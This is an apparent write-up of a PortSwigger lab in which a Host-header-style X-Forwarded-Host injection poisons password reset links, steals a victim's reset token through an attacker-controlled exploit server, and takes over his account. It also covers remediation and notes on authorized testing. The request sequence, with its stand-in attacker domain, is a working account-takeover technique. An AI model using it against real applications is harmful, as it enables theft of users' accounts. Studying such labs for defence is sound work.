# Password Reset Poisoning via Middleware

**Difficulty:** Practitioner  
**Vulnerability:** Password Reset Poisoning  
**Attack Type:** Host Header Injection / Account Takeover  
**Testing Tool:** Caido  
**Target:** PortSwigger Web Security Academy

## 1. Vulnerability Overview

Password Reset Poisoning occurs when an application uses attacker-controlled HTTP headers to construct password reset URLs.

In this lab, the application trusted the `X-Forwarded-Host` header when generating password reset links.

By supplying an attacker-controlled domain through this header, I was able to manipulate the reset link sent to the victim.

When Carlos received the password reset email and clicked the poisoned link, his browser sent a request containing the password reset token to my Exploit Server.

By capturing this token, I was able to reset Carlos's password and take over his account.

## 2. Source & Sink Identification

**Source — Attacker-Controlled Input**

```http
X-Forwarded-Host: attacker-domain.com
```

The application accepted the `X-Forwarded-Host` header without properly validating whether it originated from a trusted proxy.

**Sink — Password Reset URL Generation**

The application used the supplied hostname when constructing the absolute password reset URL.

Conceptually, the vulnerable behavior was:

```text
https://<X-Forwarded-Host>/forgot-password?token=<reset-token>
```

This allowed an attacker to control the destination domain of the password reset link.

## 3. Vulnerable Behavior Analysis

The original password reset request was:

```http
POST /forgot-password HTTP/1.1
Host: <lab-domain>
Content-Type: application/x-www-form-urlencoded

username=wiener
```

After understanding the request structure, I modified it to target Carlos.

### Modified Request

```http
POST /forgot-password HTTP/1.1
Host: <lab-domain>
X-Forwarded-Host: <exploit-server-domain>
Content-Type: application/x-www-form-urlencoded

username=carlos
```

**Important Header Difference:**

- `Host`: Identifies the destination host receiving the HTTP request.
- `X-Forwarded-Host`: Commonly used by reverse proxies to communicate the original host to backend applications.

I kept the original `Host` unchanged because the request still needed to reach the PortSwigger lab server.

I injected the Exploit Server hostname into `X-Forwarded-Host` because the application trusted this value when constructing the password reset URL.

I did not include `https://` because `X-Forwarded-Host` expects a hostname, not a complete URL.

## 4. Proof of Concept (PoC)

### Step 1 — Capture the Password Reset Request

I submitted a password reset request for my own account (`wiener`) and captured the following endpoint using Caido:

```http
POST /forgot-password
```

This helped identify the request structure and the parameter required for password reset.

### Step 2 — Poison the Reset URL

I modified the request:

```http
X-Forwarded-Host: <exploit-server-domain>
```

And changed the request body:

```text
username=carlos
```

The server responded with:

```http
HTTP/1.1 200 OK
```

The response indicated that a password reset email had been requested.

### Step 3 — Victim Receives the Poisoned Email

After processing the request, the application sent a password reset email to Carlos.

The important detail is that I did not need to send Carlos an email manually.

The application's own password reset functionality generated and delivered the email. However, because the application trusted my injected `X-Forwarded-Host` value, the reset link inside the email pointed to my Exploit Server instead of the legitimate application domain.

Conceptually, the victim received a link similar to:

```text
https://<exploit-server-domain>/forgot-password?temp-forgot-password-token=<reset-token>
```

### Step 4 — Victim Clicks the Poisoned Link

The lab scenario specifies that Carlos carelessly clicks links in received emails.

After Carlos clicked the reset link, his browser sent an HTTP request to my Exploit Server.

This was the critical part of the attack:

- The victim received the password reset email.
- The email contained the attacker-controlled reset URL.
- Carlos clicked the link.
- His browser requested the URL containing the reset token.
- The request reached my Exploit Server.

### Step 5 — Capture the Password Reset Token

I opened the Exploit Server and checked its **Access Log**.

An incoming request appeared:

```http
GET /forgot-password?temp-forgot-password-token=<captured-token> HTTP/1.1
User-Agent: Mozilla/5.0 (Victim) ...
```

The `Victim` User-Agent indicated that the request originated from the lab's simulated victim browser.

The reset token was exposed in the URL's query parameter and captured in the Access Log.

**Why did the Exploit Server return 404?**

The Exploit Server did not have a `/forgot-password` endpoint. However, the incoming request had already been recorded in its Access Log.

Therefore, the 404 response did not prevent token capture.

### Step 6 — Use the Captured Token

I copied the captured token and replaced the Exploit Server domain with the original lab domain.

The resulting URL followed this structure:

```text
https://<lab-domain>/forgot-password?temp-forgot-password-token=<captured-token>
```

This allowed me to access the legitimate password reset functionality using Carlos's captured token.

### Step 7 — Reset Carlos's Password

I submitted a new password through the password reset form.

The request contained:

```http
POST /forgot-password?temp-forgot-password-token=<captured-token>
```

With the form parameters:

```text
temp-forgot-password-token=<captured-token>
new-password-1=<new-password>
new-password-2=<new-password>
```

The server returned:

```http
HTTP/1.1 302 Found
Location: /
```

This indicated that the password reset operation had been accepted.

### Step 8 — Authenticate as Carlos

I logged in using:

```text
Username: carlos
Password: <new-password>
```

The application returned:

```http
HTTP/1.1 302 Found
Location: /my-account?id=carlos
```

A subsequent request to `/my-account?id=carlos` returned HTTP 200 and displayed Carlos's account information.

The lab was successfully solved.

## 5. Payload Breakdown

| Component | Purpose |
|---|---|
| `POST /forgot-password` | Initiates the password reset process |
| `Host: <lab-domain>` | Keeps the request directed to the legitimate lab server |
| `X-Forwarded-Host` | Attempts to control the hostname used in reset URL generation |
| `username=carlos` | Requests a reset link for the victim |
| `temp-forgot-password-token` | Identifies the password reset operation |

## 6. Attack Flow

1. Identify the password reset endpoint.
2. Capture the request using Caido.
3. Inject an attacker-controlled hostname through `X-Forwarded-Host`.
4. Submit a password reset request for Carlos.
5. The application sends Carlos a password reset email containing the poisoned link.
6. Carlos clicks the link, causing his browser to request the attacker-controlled domain.
7. Capture the reset token from the Exploit Server Access Log.
8. Replace the attacker-controlled domain with the original application domain.
9. Use the captured token to reset Carlos's password.
10. Log in as Carlos and confirm account takeover.

## 7. Impact

Successful exploitation can result in:

- Password reset token disclosure.
- Unauthorized password changes.
- Account takeover.
- Unauthorized access to sensitive user information.
- Potential compromise of other accounts if the same reset mechanism affects multiple users.

The severity depends on the application's password reset implementation, token validity, and victim interaction requirements.

## 8. Remediation

**1. Use a Trusted Application Origin**

Generate password reset URLs using a predefined, trusted application URL rather than request-controlled headers.

**2. Validate Proxy Headers**

Only trust forwarding headers received from explicitly configured reverse proxies.

The reverse proxy should remove or overwrite untrusted client-supplied forwarding headers.

**3. Secure Password Reset Tokens**

- Generate cryptographically secure, unpredictable tokens.
- Bind each token to the intended user and reset operation.
- Make tokens single-use.
- Apply a short expiration time.
- Invalidate tokens after successful password changes.

**4. Avoid Sensitive Information Leakage**

Ensure reset tokens are never sent to attacker-controlled external domains. Use appropriate Referrer-Policy settings and avoid unnecessary third-party resources on reset pages.

## 9. Key Learning Points

- `Host` and `X-Forwarded-Host` serve different purposes.
- Forwarding headers are not automatically trustworthy just because they have an `X-Forwarded` prefix.
- Middleware and reverse proxy configurations can introduce security vulnerabilities.
- The application itself delivers the poisoned reset email; the attacker manipulates the link inside it.
- Victim interaction is necessary in this lab because Carlos must click the malicious reset link.
- Password reset tokens behave like temporary bearer credentials.
- A 404 response from an attacker-controlled endpoint does not necessarily mean token capture failed.
- Always validate the impact by completing the password reset and authenticating as the affected account in an authorized test environment.

## 10. Real-World Testing Notes

A dedicated domain or server is not always necessary during an authorized penetration test.

**Option 1 — Burp Collaborator / OAST**

- Generate a unique Collaborator payload or OAST hostname.
- Inject it into `X-Forwarded-Host`.
- Use an authorized test account and mailbox to trigger the reset flow.
- Monitor HTTP/DNS interactions.
- Check whether the incoming request exposes a reset token in its path or query string.

**Option 2 — Webhook.site**

- Generate a unique webhook URL.
- Use its hostname in the relevant header.
- Trigger the password reset flow using an authorized test account.
- Inspect incoming HTTP requests and their query parameters.

**Option 3 — Custom HTTP Endpoint**

- Run a small Python HTTP server to receive incoming requests.
- Expose it through a controlled public endpoint, such as Cloudflare Tunnel.
- Log incoming paths and query parameters for testing.

**Practical Recommendation:**

For this type of manual testing, Burp Collaborator or another OAST service is usually the simplest starting point. Webhook.site is a convenient alternative for inspecting HTTP requests. A custom Python server is useful when more control over request handling is required.

Only capture and use reset tokens belonging to explicitly authorized test accounts. Do not reset real users' passwords without explicit authorization.

**References:**
- [PortSwigger — Password reset poisoning via middleware](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware)
- [PortSwigger — Password Reset Poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning)
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
